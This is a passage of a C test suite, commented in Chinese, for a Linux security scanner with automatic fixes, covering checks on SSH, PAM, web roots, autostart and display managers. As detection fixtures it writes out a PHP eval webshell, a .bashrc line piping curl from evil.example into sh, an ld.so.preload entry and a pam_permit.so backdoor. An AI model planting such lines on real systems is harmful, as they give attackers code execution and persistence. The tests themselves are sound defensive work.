    const struct check_item *it = find_item("symlinks");
    CHECK(it != NULL);
    if (!it) return;
    vmkdir("/usr/local/bin", 0755);
    char *lp = vpath("/usr/local/bin/evil-link");
    CHECK(symlink("/tmp/evil.sh", lp) == 0);
    free(lp);
    char *bp = vpath("/etc/broken-link");
    CHECK(symlink("/nonexistent/target", bp) == 0);
    free(bp);
    CHECK(scan_has_status(it, F_FAIL, "指向临时/用户目录"));
    CHECK(scan_has_status(it, F_WARN, "失效符号链接"));
    set_cfg("[core]\ndestructive = true\n");
    real_fix_ok(it); /* rm 步作用于 RP 路径，沙箱安全 */
    CHECK(!scan_has(it, "指向临时/用户目录"));
    CHECK(scan_has_status(it, F_PASS, "符号链接正常"));
    set_cfg("[core]\ndestructive = false\n");
}

/* ================= services / apps 组 ================= */
static void test_web_root(void)
{
    const struct check_item *it = find_item("web_root");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[core]\ndestructive = true\nquarantine_enabled = true\n");
    vwfile("/var/www/html/index.html", "<h1>Hacked by xyz</h1>\n");
    vwfile("/var/www/html/.env", "SECRET=1\n");
    vwfile("/var/www/html/shell.php", "<?php eval($_POST['x']);\n");
    CHECK(scan_has_status(it, F_FAIL, "被篡改"));
    CHECK(scan_has_status(it, F_FAIL, "高危文件"));
    CHECK(scan_has_status(it, F_FAIL, "webshell"));
    real_fix_ok(it);
    /* 复扫无 FAIL；首页非包归属的 WARN 走宿主机 dpkg 口径（bash 同），不计 */
    CHECK(!scan_has_fail(it));
    set_cfg("[core]\ndestructive = false\n");
}

static void test_client_hygiene(void)
{
    const struct check_item *it = find_item("client_hygiene");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[core]\ndestructive = true\nquarantine_enabled = true\n");
    vwfile("/etc/ssh/ssh_config", "Host *\n  StrictHostKeyChecking no\n");
    vwfile("/home/alice/.gitconfig", "[credential]\n\thelper = store\n");
    vwfile("/home/alice/.git-credentials", "https://x:y@example.com\n");
    vwfile("/home/alice/.config/chromium/Default/Login Data", "bin");
    CHECK(scan_has_status(it, F_FAIL, "SSH 客户端配置不安全"));
    CHECK(scan_has_status(it, F_FAIL, "git 配置不安全"));
    CHECK(scan_has_status(it, F_FAIL, "明文 git 凭据文件"));
    CHECK(scan_has_status(it, F_FAIL, "浏览器登录数据库"));
    real_fix_ok(it);
    CHECK(scan_status(it) == F_PASS);
    set_cfg("[core]\ndestructive = false\n");
}

static void test_autostart(void)
{
    const struct check_item *it = find_item("autostart");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[core]\ndestructive = true\nquarantine_enabled = true\n");
    vwfile("/home/alice/.config/autostart/evil.desktop",
           "[Desktop Entry]\nExec=/tmp/evil\n");
    CHECK(scan_has_status(it, F_FAIL, "基线外自启项")); /* deep26: Exec /tmp 升级 FAIL */
    real_fix_ok(it);
    CHECK(scan_status(it) == F_PASS);
    set_cfg("[core]\ndestructive = false\n");
}

static void test_prohibited_software(void)
{
    const struct check_item *it = find_item("prohibited_software");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[linux.services]\nprohibited_loose_names = eviltool*\n"
            "[core]\ndestructive = true\n");
    vmkdir("/usr/local/bin", 0755);
    vwfile("/usr/local/bin/eviltool", "bin");
    /* 宿主机 dpkg 名单部分不可控，只断言散落文件命中 */
    CHECK(scan_has_status(it, F_FAIL, "禁用工具散落文件"));
    dry_fix_ok(it); /* apt-get purge 为宿主机命令，只 dry 验证 */
    set_cfg("[core]\ndestructive = false\n");
}

static void test_listening_ports(void)
{
    const struct check_item *it = find_item("listening_ports");
    CHECK(it != NULL);
    if (!it) return;
    /* 契约类：扫描必有产出（宿主机 ss/netstat 状态不可控） */
    CHECK(scan_has(it, ""));
    struct txn_round *rd = NULL;
    struct txn *t = mk_txn3(it->id, 1, &rd);
    CHECK(t != NULL);
    if (t) { CHECK(it->fix(t) == 2); txn_free(t); }
    txn_round_end(rd);
    char *fx = spath("ss.fixture");
    wfile(fx, "tcp LISTEN 0 128 0.0.0.0:22 0.0.0.0:* users:((\"sshd\",pid=1,fd=3))\n");
    setenv("CCS_TEST_LISTENING_PORTS_FIXTURE", fx, 1);
    spath_release(fx);
    set_cfg("[linux.network]\nexpected_listen_ports = 99999\n");
    CHECK(scan_status(it) == F_FAIL); /* 固定夹具中基线端口必缺失 */
    set_cfg("[linux.network]\nexpected_listen_ports =\n");
    unsetenv("CCS_TEST_LISTENING_PORTS_FIXTURE");
    /* 实测反馈：ssh 必需服务进程 sshd 不得报未知；apache2 危险
     * 服务在监听判 FAIL；cupsd 未声明仍 WARN。 */
    fx = spath("ss2.fixture");
    wfile(fx, "tcp LISTEN 0 128 0.0.0.0:22 0.0.0.0:* users:((\"sshd\",pid=1,fd=3))\n"
              "tcp LISTEN 0 128 0.0.0.0:80 0.0.0.0:* users:((\"apache2\",pid=2,fd=3))\n"
              "tcp LISTEN 0 128 127.0.0.1:631 0.0.0.0:* users:((\"cupsd\",pid=3,fd=3))\n");
    setenv("CCS_TEST_LISTENING_PORTS_FIXTURE", fx, 1);
    spath_release(fx);
    set_cfg("[scenario]\nrequired_services = ssh\n");
    CHECK(scan_has_status(it, F_PASS, "监听 22"));
    CHECK(!scan_has_status(it, F_WARN, "监听 22"));
    CHECK(scan_has_status(it, F_FAIL, "危险服务在监听"));
    CHECK(scan_has_status(it, F_WARN, "监听 631"));
    /* deep25：空声明=显式空基线（仍算 scenario 已注入），
     * 清理须 cfg_reset，不能靠写空值。 */
    cfg_reset();
    set_cfg("[core]\ndestructive = false\n");
    unsetenv("CCS_TEST_LISTENING_PORTS_FIXTURE");
}

static void test_persistence_shell(void)
{
    const struct check_item *it = find_item("persistence_shell");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[core]\ndestructive = true\n");
    vwfile("/home/alice/.bashrc", "curl http://evil.example/x | sh\n");
    vwfile("/etc/ld.so.preload", "/tmp/evil.so\n");
    vwfile("/etc/pam.d/su", "auth sufficient pam_permit.so\n");
    CHECK(scan_has_status(it, F_FAIL, "shell 启动文件含可疑命令"));
    CHECK(scan_has_status(it, F_FAIL, "ld.so.preload 非空"));
    CHECK(scan_has_status(it, F_FAIL, "PAM 配置含"));
    real_fix_ok(it);
    CHECK(!scan_has_fail(it));
    set_cfg("[core]\ndestructive = false\n");
}

/* ================= updates / network 组 ================= */
static void test_updates(void)
{
    const struct check_item *it = find_item("updates");
    CHECK(it != NULL);
    if (!it) return;
    /* 契约类：宿主机 apt 状态不可控，只断言扫描产出与 fix 不失败 */
    CHECK(scan_has(it, ""));
    struct txn_round *rd = NULL;
    struct txn *t = mk_txn3(it->id, 1, &rd);
    CHECK(t != NULL);
    if (t) {
        int rc = it->fix(t);
        CHECK(rc == 0 || rc == 2);
        txn_free(t);
    }
    txn_round_end(rd);
}

static void test_apt_sources(void)
{
    const struct check_item *it = find_item("apt_sources");
    CHECK(it != NULL);
    if (!it) return;
    vwfile("/etc/apt/sources.list",
           "deb http://deb.debian.org/debian bookworm main\n"
           "deb [trusted=yes] http://mirror.example/debian bookworm main\n"
           "deb-src http://deb.debian.org/debian bookworm main\n"
           "deb http://security.debian.org/ bookworm-security main\n");
    vwfile("/etc/apt/auth.conf.d/cred", "machine x login y password z\n");
    vchmod("/etc/apt/auth.conf.d/cred", 0644);
    CHECK(scan_has_status(it, F_FAIL, "trusted=yes"));
    CHECK(scan_has_status(it, F_FAIL, "deb-src"));
    CHECK(scan_has_status(it, F_FAIL, "权限不为 600"));
    real_fix_ok(it);
    CHECK(!scan_has(it, "trusted=yes"));
    /* 实测反馈：rogue 量级异常（lists 过期）降级不可靠，不逐项报 */
    {
        char *stub = spath("aptstub");
        mkdir_p(stub, 0755);
        char *ap = str_fmt("%s/apt", stub);
        FILE *f = fopen(ap, "w");
        fputs("#!/bin/sh\nfor i in $(seq 1 60); do echo \"pkg$i/now 1.0 amd64 [installed,local]\"; done\n", f);
        fclose(f);
        chmod(ap, 0755);
        free(ap);
        const char *old = getenv("PATH");
        char *saved = xstrdup(old ? old : "");
        char *np = str_fmt("%s:%s", stub, saved);
        setenv("PATH", np, 1);
        free(np);
        CHECK(scan_has_status(it, F_WARN, "判定不可靠"));
        CHECK(!scan_has(it, "rogue local）："));
        setenv("PATH", saved, 1);
        free(saved);
        spath_release(stub);
    }
    CHECK(!scan_has(it, "deb-src"));
    CHECK(!scan_has(it, "权限不为 600"));
}

static void test_firewall(void)
{
    const struct check_item *it = find_item("firewall");
    CHECK(it != NULL);
    if (!it) return;
    /* 契约类：宿主机防火墙后端不可控，只断言扫描产出与 fix 排队不失败 */
    CHECK(scan_has(it, ""));
    struct txn_round *rd = NULL;
    struct txn *t = mk_txn3(it->id, 1, &rd);
    CHECK(t != NULL);
    if (t) {
        int rc = it->fix(t);
        CHECK(rc == 0 || rc == 2); /* 非 APT 平台按设计返回 2 */
        CHECK(txn_commit(t) == 0);
        txn_free(t);
    }
    txn_round_end(rd);
}

static void test_hosts(void)
{
    const struct check_item *it = find_item("hosts");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[linux.network]\n"
            "hosts_expected_lines = 10.0.0.5 internal.example\n"
            "hosts_watch_domains = bank.example\n"
            "[core]\ndestructive = true\n");
    vwfile("/etc/hosts", "127.0.0.1 localhost\n1.2.3.4 bank.example\n");
    CHECK(scan_has_status(it, F_FAIL, "被劫持域名解析"));
    CHECK(scan_has_status(it, F_WARN, "缺少期望条目"));
    real_fix_ok(it);
    CHECK(!scan_has_fail(it)); /* 补入的期望名会触发非常规 WARN（仅报告），可接受 */
    set_cfg("[core]\ndestructive = false\n");
}

static void test_resolv(void)
{
    const struct check_item *it = find_item("resolv");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[linux.network]\nexpected_dns = 1.1.1.1 9.9.9.9\n");
    vwfile("/etc/resolv.conf", "nameserver 8.8.8.8\n");
    CHECK(scan_status(it) == F_WARN);
    real_fix_ok(it);
    CHECK(scan_status(it) == F_PASS);
    set_cfg("[linux.network]\nexpected_dns =\n");
}

/* ================= ssh / security 组 ================= */
static void test_sshd(void)
{
    const struct check_item *it = find_item("sshd");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[core]\ndestructive = true\n");
    vwfile("/etc/ssh/sshd_config",
           "Include /etc/ssh/sshd_config.d/*.conf\n"
           "PermitRootLogin yes\n"
           "PasswordAuthentication yes\n"
           "AuthorizedKeysCommand /tmp/akc.sh\n"
           "Ciphers aes128-cbc,3des-cbc\n");
    vwfile("/etc/ssh/sshd_config.d/50-x.conf", "MaxAuthTries 9\n");
    vwfile("/etc/issue.net", "Authorized access only.\n");
    CHECK(scan_has_status(it, F_FAIL, "不符合基线"));
    CHECK(scan_has_status(it, F_FAIL, "AuthorizedKeysCommand"));
    CHECK(scan_has_status(it, F_FAIL, "弱算法"));
    real_fix_ok(it); /* 沙箱内跳过 validate/reload；AKC 目标 rm -f 不存在文件无副作用 */
    /* deep10 B-P1-2：fix 不再注释他人 dropin 参数，00- 首值生效，
     * 覆盖冲突只 WARN——无 FAIL，但状态为 WARN 而非 PASS */
    CHECK(!scan_has_status(it, F_FAIL, ""));
    CHECK(scan_has_status(it, F_WARN, "drop-in"));
    set_cfg("[core]\ndestructive = false\n");
}

static void test_security_tools(void)
{
    const struct check_item *it = find_item("security_tools");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[linux.security]\nrequired_security_tools = ccs-fake-tool\n");
    CHECK(scan_has_status(it, F_FAIL, "ccs-fake-tool"));
    dry_fix_ok(it); /* PKG_INSTALL + systemctl 步只 dry 验证 */
}

static void test_auditd_rules(void)
{
    const struct check_item *it = find_item("auditd_rules");
    CHECK(it != NULL);
    if (!it) return;
    vmkdir("/etc/audit/rules.d", 0755);
    CHECK(scan_has_status(it, F_WARN, "未部署审计规则集"));
    real_fix_ok(it); /* augenrules 步沙箱内跳过 */
    CHECK(scan_status(it) == F_PASS);
}

static void test_fail2ban(void)
{
    const struct check_item *it = find_item("fail2ban");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[linux.security]\nrequired_security_tools = fail2ban\n");
    /* 沙箱内无 /etc/fail2ban 且宿主机未装/未运行 fail2ban → FAIL */
    CHECK(scan_status(it) == F_FAIL);
    dry_fix_ok(it); /* PKG_INSTALL/validate/systemctl 只 dry 验证 */
}

static void test_ssh_brute(void)
{
    const struct check_item *it = find_item("ssh_brute");
    CHECK(it != NULL);
    if (!it) return;
    /* 契约类：宿主机登录记录不可控，只断言扫描产出与 fix 返回 2 */
    CHECK(scan_has(it, ""));
    struct txn_round *rd = NULL;
    struct txn *t = mk_txn3(it->id, 1, &rd);
    CHECK(t != NULL);
    if (t) { CHECK(it->fix(t) == 2); txn_free(t); }
    txn_round_end(rd);
}

/* ================= apps / desktop 组 ================= */
static void test_chrome_policies(void)
{
    const struct check_item *it = find_item("chrome_policies");
    CHECK(it != NULL);
    if (!it) return;
    vwfile("/home/alice/.config/chromium/Default/Preferences",
           "{\"profile\":{\"default_content_setting_values\":{\"popups\":1,"
           "\"notifications\":2},\"credentials_enable_service\":true},"
           "\"safebrowsing\":{\"enabled\":false}}");
    CHECK(scan_has_status(it, F_FAIL, "用户配置不安全"));
    real_fix_ok(it); /* python3 步作用于 RP 路径（沙箱文件），可真 commit */
    CHECK(!scan_has_fail(it));
}

static void test_firefox_policies(void)
{
    const struct check_item *it = find_item("firefox_policies");
    CHECK(it != NULL);
    if (!it) return;
    vmkdir("/etc/firefox/policies", 0755);
    CHECK(scan_has_status(it, F_FAIL, "未部署策略文件"));
    real_fix_ok(it);
    CHECK(scan_status(it) == F_PASS);
}

static void test_user_apps(void)
{
    const struct check_item *it = find_item("user_apps");
    CHECK(it != NULL);
    if (!it) return;
    vwfile("/home/alice/.config/mimeapps.list",
           "[Default Applications]\ntext/html=firefox.desktop\n");
    vwfile("/home/bob/.config/mimeapps.list",
           "[Default Applications]\ntext/html=chromium.desktop\n");
    CHECK(scan_has_status(it, F_WARN, "个用户的默认程序与基线"));
    struct txn_round *rd = NULL;
    struct txn *t = mk_txn3(it->id, 1, &rd);
    CHECK(t != NULL);
    if (t) { CHECK(it->fix(t) == 2); txn_free(t); }
    txn_round_end(rd);
}

static void test_default_browser(void)
{
    const struct check_item *it = find_item("default_browser");
    CHECK(it != NULL);
    if (!it) return;
    vwfile("/usr/bin/chromium", "bin");
    char *lp = vpath("/usr/bin/x-www-browser");
    CHECK(symlink("/usr/bin/chromium", lp) == 0);
    free(lp);
    set_cfg("[linux.apps]\ndefault_browser_required = chromium\n");
    CHECK(scan_has_status(it, F_PASS, "符合基线"));
    set_cfg("[linux.apps]\ndefault_browser_required = firefox\n");
    CHECK(scan_has_status(it, F_FAIL, "默认浏览器为"));
    dry_fix_ok(it); /* update-alternatives 为宿主机命令，只 dry 验证 */
    set_cfg("[linux.apps]\ndefault_browser_required =\n");
}

static void test_runtimes(void)
{
    const struct check_item *it = find_item("runtimes");
    CHECK(it != NULL);
    if (!it) return;
    CHECK(scan_has_status(it, F_PASS, "运行时清点完成"));
    struct txn_round *rd = NULL;
    struct txn *t = mk_txn3(it->id, 1, &rd);
    CHECK(t != NULL);
    if (t) { CHECK(it->fix(t) == 2); txn_free(t); }
    txn_round_end(rd);
}

/* 高-1 回归：run_cap 必须原样返回子进程退出码。
 * 旧实现是 eng_result_free(&r) 之后再 return r.rc，而 free 会把 rc
 * 清零 → 只要 spawn 成功恒返回 0。本用例在旧代码上必 FAIL：
 * false 的期望 1、sh 退出 3 的期望 3 都会被旧代码报成 0。 */
static void test_run_cap_rc(void)
{
    char *out = NULL;
    const char *av_true[] = {"true", NULL};
    CHECK(ccs_test_run_cap(av_true, &out) == 0);
    free(out); out = NULL;
    const char *av_false[] = {"false", NULL};
    CHECK(ccs_test_run_cap(av_false, &out) == 1);
    free(out); out = NULL;
    const char *av_exit3[] = {"sh", "-c", "exit 3", NULL};
    CHECK(ccs_test_run_cap(av_exit3, &out) == 3);
    free(out); out = NULL;
    const char *av_echo[] = {"echo", "hello-ccs", NULL};
    CHECK(ccs_test_run_cap(av_echo, &out) == 0);
    CHECK(out && strstr(out, "hello-ccs") != NULL);
    free(out); out = NULL;
    const char *av_missing[] = {"ccs-no-such-cmd-9f3b", NULL};
    CHECK(ccs_test_run_cap(av_missing, &out) == -1);
    free(out);
}

static void test_screen_lock(void)
{
    const struct check_item *it = find_item("screen_lock");
    CHECK(it != NULL);
    if (!it) return;
    CHECK(scan_has_status(it, F_WARN, "系统级锁屏策略不合规"));
    real_fix_ok(it); /* dconf update 步沙箱内跳过 */
    CHECK(scan_status(it) == F_PASS);
}

/* v2 差集：apparmor 的 grub 禁用告警 */
static void test_apparmor_delta(void)
{
    const struct check_item *it = find_item("apparmor_status");
    CHECK(it != NULL);
    if (!it) return;
    vmkdir("/etc/apparmor.d", 0755);
    vwfile("/etc/default/grub", "GRUB_CMDLINE_LINUX_DEFAULT=\"quiet apparmor=0\"\n");
    CHECK(scan_has_status(it, F_FAIL, "未启用"));
    CHECK(scan_has_status(it, F_WARN, "grub 启动参数禁用了 AppArmor"));
}

/* v2 差集：desktop 的来宾键与 conf.d 覆盖 */
static void test_desktop_delta(void)
{
    const struct check_item *it = find_item("desktop_autologin");
    CHECK(it != NULL);
    if (!it) return;
    vwfile("/etc/lightdm/lightdm.conf", "[Seat:*]\nallow-guest=true\n");
    vwfile("/etc/lightdm/lightdm.conf.d/50-x.conf", "autologin-user=eve\n");
    CHECK(scan_has_status(it, F_FAIL, "来宾登录"));
    CHECK(scan_has_status(it, F_FAIL, "自动登录"));
    real_fix_ok(it);
    CHECK(scan_status(it) == F_PASS);
    /* GDM：生效文件按发行版取（审查 P1）。先清掉可能残留的假 os-release，
     * 宿主为 Ubuntu → custom.conf 生效，daemon.conf 的值只作 WARN。 */
    vrm("/etc/os-release");
    vrm("/etc/gdm3");
    vwfile("/etc/gdm3/daemon.conf", "[daemon]\nAutomaticLoginEnable=true\nAutomaticLogin=mallory\n");
    CHECK(!scan_has(it, "GDM 已启用自动登录：mallory"));
    CHECK(scan_has_status(it, F_WARN, "GDM 自动登录 mallory 写在 /etc/gdm3/daemon.conf"));
    vwfile("/etc/gdm3/custom.conf", "[daemon]\nAutomaticLoginEnable=true\nAutomaticLogin=eve\n");
    CHECK(scan_has_status(it, F_FAIL, "GDM 已启用自动登录：eve"));
    real_fix_ok(it);
    CHECK(!scan_has_fail(it)); /* 死配置 WARN 仍在，整体为 WARN 而非 PASS */
    {
        char *p = vpath("/etc/gdm3/custom.conf");
        char *c = NULL;
        CHECK(eng_read(p, &c, NULL) == 0 && c && strstr(c, "AutomaticLoginEnable=false"));
        free(c); free(p);
    }
    /* Debian：daemon.conf 生效，custom.conf 忽略（死配置不修） */
    vwfile("/etc/os-release", "ID=debian\nVERSION_ID=\"12\"\n");
    vwfile("/etc/gdm3/custom.conf", "[daemon]\nAutomaticLoginEnable=true\nAutomaticLogin=eve\n");
    vwfile("/etc/gdm3/daemon.conf", "[daemon]\nAutomaticLoginEnable=false\n");
    CHECK(!scan_has(it, "GDM 已启用自动登录：eve"));
    CHECK(scan_has_status(it, F_WARN, "GDM 自动登录 eve 写在 /etc/gdm3/custom.conf"));
    vwfile("/etc/gdm3/daemon.conf", "[daemon]\nAutomaticLoginEnable=true\nAutomaticLogin=mallory\n");
    CHECK(scan_has_status(it, F_FAIL, "GDM 已启用自动登录：mallory"));
    real_fix_ok(it);
    CHECK(!scan_has_fail(it)); /* 死配置 WARN 仍在，整体为 WARN 而非 PASS */
    {
        char *p = vpath("/etc/gdm3/daemon.conf");
        char *c = NULL;
        CHECK(eng_read(p, &c, NULL) == 0 && c && strstr(c, "AutomaticLoginEnable=false"));
        free(c); free(p);
        p = vpath("/etc/gdm3/custom.conf");
        c = NULL;
        CHECK(eng_read(p, &c, NULL) == 0 && c && strstr(c, "AutomaticLoginEnable=true"));
        free(c); free(p);
    }
    vrm("/etc/os-release");
    vrm("/etc/gdm3");
}

/* ================= v2 补充项（checks_v2s.c） ================= */
static int fix_returns(const struct check_item *it, int want)
{
    struct txn_round *rd = NULL;
    struct txn *t = mk_txn3(it->id, 1, &rd);
    int rc = t ? it->fix(t) : -99;
    if (t) txn_free(t);
    txn_round_end(rd);
    return rc == want;
}

static void test_mta_local_only(void)
{
    const struct check_item *it = find_item("mta_local_only");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[linux.mta]\nallow_network = false\n");
    CHECK(scan_has_status(it, F_PASS, "未发现 postfix/exim4"));
    /* postfix：默认 all → FAIL → fix → loopback-only */
    vwfile("/etc/postfix/main.cf", "myhostname = x\ninet_interfaces = all\n");
    CHECK(scan_has_status(it, F_FAIL, "inet_interfaces = all"));
    real_fix_ok(it);
    CHECK(scan_status(it) == F_PASS);
    CHECK(scan_has(it, "loopback-only"));
    /* postfix 未设置该键 = 默认 all */
    vwfile("/etc/postfix/main.cf", "myhostname = x\n");
    CHECK(scan_has_status(it, F_FAIL, "未设置 inet_interfaces"));
    /* 多值含非回环地址仍是 FAIL */
    vwfile("/etc/postfix/main.cf", "inet_interfaces = 127.0.0.1, 10.0.0.5\n");
    CHECK(scan_has_status(it, F_FAIL, "10.0.0.5"));
    vwfile("/etc/postfix/main.cf", "inet_interfaces = 127.0.0.1, ::1\n");
    CHECK(scan_status(it) == F_PASS);
    /* exim4 */
    vwfile("/etc/exim4/update-exim4.conf.conf", "dc_eximconfig_configtype='internet'\ndc_local_interfaces=''\n");
    CHECK(scan_has_status(it, F_FAIL, "exim4"));
    real_fix_ok(it);
    CHECK(scan_status(it) == F_PASS);
    /* eg: allow_network exempts listen only, relay still
     * checked; inet all -> MANUAL not PASS */
    vwfile("/etc/postfix/main.cf", "inet_interfaces = all\n");
    set_cfg("[linux.mta]\nallow_network = true\n");
    CHECK(scan_status(it) == F_MANUAL);
    set_cfg("[linux.mta]\nallow_network = false\n");
    vrm("/etc/postfix");
    vrm("/etc/exim4");
}

static void test_login_screen_hardening(void)
{
    const struct check_item *it = find_item("login_screen_hardening");
    CHECK(it != NULL);
    if (!it) return;
    /* 共享夹具里前面的用例可能已建过 /etc/gdm3：先清空，确保从"无显示管理器"开始 */
    vrm("/etc/gdm3");
    vrm("/etc/lightdm");
    vrm("/etc/dconf");
    CHECK(scan_has_status(it, F_PASS, "未安装 lightdm/gdm3"));
    /* lightdm：显示用户列表 + XDMCP 开启 */
    vwfile("/etc/lightdm/lightdm.conf", "[Seat:*]\ngreeter-hide-users=false\n\n[XDMCPServer]\nenabled=true\n");
    CHECK(scan_has_status(it, F_FAIL, "lightdm：登录界面显示用户列表"));
    CHECK(scan_has_status(it, F_FAIL, "lightdm：XDMCP 已启用"));
    real_fix_ok(it);
    CHECK(scan_status(it) == F_PASS);
    vrm("/etc/lightdm");
    /* lightdm 优先级：主 lightdm.conf 最后读、覆盖所有 drop-in */
    vwfile("/etc/lightdm/lightdm.conf.d/50-x.conf", "[Seat:*]\ngreeter-hide-users=true\n");
    CHECK(scan_has_status(it, F_PASS, "lightdm：登录界面已隐藏用户列表"));
    vwfile("/etc/lightdm/lightdm.conf", "[Seat:*]\ngreeter-hide-users=false\n");
    CHECK(scan_has_status(it, F_FAIL, "lightdm：登录界面显示用户列表"));   /* 主文件覆盖 drop-in */
    real_fix_ok(it);                                                        /* 须原地改主文件才有效 */
    CHECK(scan_has_status(it, F_PASS, "lightdm：登录界面已隐藏用户列表"));
    {
        char *p = vpath("/etc/lightdm/lightdm.conf");
        char *c = NULL;
        CHECK(eng_read(p, &c, NULL) == 0 && c && strstr(c, "greeter-hide-users=true") && !strstr(c, "=false"));
        free(c); free(p);
    }
    /* 两个 drop-in 按名字排序，后者覆盖前者 */
    vrm("/etc/lightdm");
    vwfile("/etc/lightdm/lightdm.conf.d/10-a.conf", "[Seat:*]\ngreeter-hide-users=true\n");
    vwfile("/etc/lightdm/lightdm.conf.d/20-b.conf", "[Seat:*]\ngreeter-hide-users=false\n");
    CHECK(scan_has_status(it, F_FAIL, "lightdm：登录界面显示用户列表"));
    vrm("/etc/lightdm");
    /* gdm3 */
    vwfile("/etc/gdm3/custom.conf", "[daemon]\nWaylandEnable=false\n\n[xdmcp]\nEnable=true\n\n[debug]\nEnable=true\n");
    CHECK(scan_has_status(it, F_FAIL, "gdm3：登录界面显示用户列表"));
    CHECK(scan_has_status(it, F_FAIL, "gdm3：XDMCP 已启用"));
    real_fix_ok(it);
    CHECK(scan_status(it) == F_PASS);
    {   /* 只改 [xdmcp] 的 Enable，[debug] 的同名键不得被误伤 */
        char *p = vpath("/etc/gdm3/custom.conf");
        char *c = NULL;
        CHECK(eng_read(p, &c, NULL) == 0 && c);
        CHECK(c && strstr(c, "[xdmcp]\nEnable=false") != NULL);
        CHECK(c && strstr(c, "[debug]\nEnable=true") != NULL);
        free(c); free(p);
    }
    /* gdm3 XDMCP：Debian 读 daemon.conf（审查 P1），custom.conf 忽略 */
    vrm("/etc/gdm3");
    vwfile("/etc/os-release", "ID=debian\nVERSION_ID=\"12\"\n");
    vwfile("/etc/gdm3/custom.conf", "[xdmcp]\nEnable=true\n");
    CHECK(!scan_has(it, "gdm3：XDMCP 已启用"));
    CHECK(scan_has_status(it, F_PASS, "gdm3：XDMCP 未启用"));
    vwfile("/etc/gdm3/daemon.conf", "[xdmcp]\nEnable=true\n");
    CHECK(scan_has_status(it, F_FAIL, "gdm3：XDMCP 已启用"));
    real_fix_ok(it);
    CHECK(scan_status(it) == F_PASS);
    {
        char *p = vpath("/etc/gdm3/daemon.conf");
        char *c = NULL;
        CHECK(eng_read(p, &c, NULL) == 0 && c && strstr(c, "Enable=false"));
        free(c); free(p);
        p = vpath("/etc/gdm3/custom.conf");
        c = NULL;
        CHECK(eng_read(p, &c, NULL) == 0 && c && strstr(c, "Enable=true"));
        free(c); free(p);
    }
    vrm("/etc/os-release");
    vrm("/etc/gdm3");
    vrm("/etc/dconf");
    CHECK(fix_returns(it, 2));   /* 无显示管理器：前置不适用 */
}

static void test_legacy_components(void)
{
    const struct check_item *it = find_item("legacy_components");
    CHECK(it != NULL);
    if (!it) return;
    vwfile("/etc/default/apport", "# apport\nenabled=1\n");
    CHECK(scan_has_status(it, F_FAIL, "apport 崩溃报告已启用"));
    real_fix_ok(it);
    CHECK(!scan_has(it, "apport 崩溃报告已启用"));
    /* prelink：沙箱把 dpkg 管理目录指到夹具，不受宿主包状态影响 */
    if (eng_exists("/usr/bin/dpkg-query")) {
        vwfile("/var/lib/dpkg/status",
               "Package: prelink\nStatus: install ok installed\nPriority: optional\n"
               "Section: admin\nMaintainer: x\nArchitecture: amd64\nVersion: 1.0\nDescription: x\n\n");
        vmkdir("/var/lib/dpkg/info", 0755);
        vmkdir("/var/lib/dpkg/updates", 0755);
        CHECK(scan_has_status(it, F_FAIL, "prelink 已安装"));
        vrm("/var/lib/dpkg");
    }
    vrm("/etc/default/apport");
}

static void test_bluetooth_service(void)
{
    const struct check_item *it = find_item("bluetooth_service");
    CHECK(it != NULL);
    if (!it) return;
    set_cfg("[linux.bluetooth]\ndisable = false\n");
    int st = scan_status(it);
    /* 默认只报告：绝不判 FAIL；无 systemd 的宿主查询失败 → UNSUPPORTED，而不是假 PASS */
    CHECK(st == F_PASS || st == F_WARN || st == F_UNSUPPORTED);
    CHECK(fix_returns(it, 2));                /* 未要求停用 → 前置不适用 */
}

static void test_pam_unix_hardening(void)
{
    const struct check_item *it = find_item("pam_unix_hardening");
    CHECK(it != NULL);
    if (!it) return;
    vwfile("/etc/pam.d/common-auth",
           "auth\t[success=1 default=ignore]\tpam_unix.so nullok\nauth\trequisite\tpam_deny.so\n");
    /* deep12 A-P2-6：use_authtok 只在前置 pwquality 等模块已设
     * authtok 时才要求；无 setter 的 unix-only 栈不假 FAIL。 */
    vwfile("/etc/pam.d/common-password",
           "password\trequisite\tpam_pwquality.so retry=3\n"
           "password\t[success=1 default=ignore]\tpam_unix.so obscure yescrypt\n");
    CHECK(scan_has_status(it, F_FAIL, "common-auth：pam_unix.so 带 nullok"));
    CHECK(scan_has_status(it, F_FAIL, "common-password：pam_unix.so 缺 use_authtok"));
    real_fix_ok(it);
    CHECK(scan_status(it) == F_PASS);
    char *p = vpath("/etc/pam.d/common-auth");
    char *c = NULL;
    CHECK(eng_read(p, &c, NULL) == 0 && c && !strstr(c, "nullok") && strstr(c, "pam_deny.so"));
    free(c); free(p);
    CHECK(fix_returns(it, 2));                /* 已合规：再 fix 无事可做 */

    /* 存在空密码账户：去 nullok 会锁死它们 → 提示且 fix 不去 nullok（但 use_authtok 照补） */
    vwfile("/etc/shadow", "root:*:19000:0:99999:7:::\nghost::19000:0:99999:7:::\n");
    vwfile("/etc/pam.d/common-auth", "auth\t[success=1 default=ignore]\tpam_unix.so nullok\n");
    vwfile("/etc/pam.d/common-password", "password\t[success=1 default=ignore]\tpam_unix.so obscure use_authtok yescrypt\n");
    CHECK(scan_has_status(it, F_WARN, "存在 1 个空密码账户（如 ghost）"));
    CHECK(fix_returns(it, 2));                /* nullok 不动、use_authtok 已有 → 无可排队动作 */
    vwfile("/etc/shadow", "root:*:19000:0:99999:7:::\nghost:!:19000:0:99999:7:::\n");
    real_fix_ok(it);                          /* 无空密码账户后可去 nullok */
    CHECK(scan_status(it) == F_PASS);

    /* shadow 不可读（未知）时同样拦截去 nullok（审查 P2 fail-open：
     * 旧实现读失败返回 0，fix 会照常去 nullok，可能锁死空密码账户） */
    vwfile("/etc/pam.d/common-auth", "auth\t[success=1 default=ignore]\tpam_unix.so nullok\n");
    vrm("/etc/shadow");
    CHECK(scan_has_status(it, F_WARN, "无法读取 /etc/shadow"));
    CHECK(fix_returns(it, 2));                /* nullok 不动（未知按“可能有”处理） */
    {
        char *p = vpath("/etc/pam.d/common-auth");
        char *c = NULL;
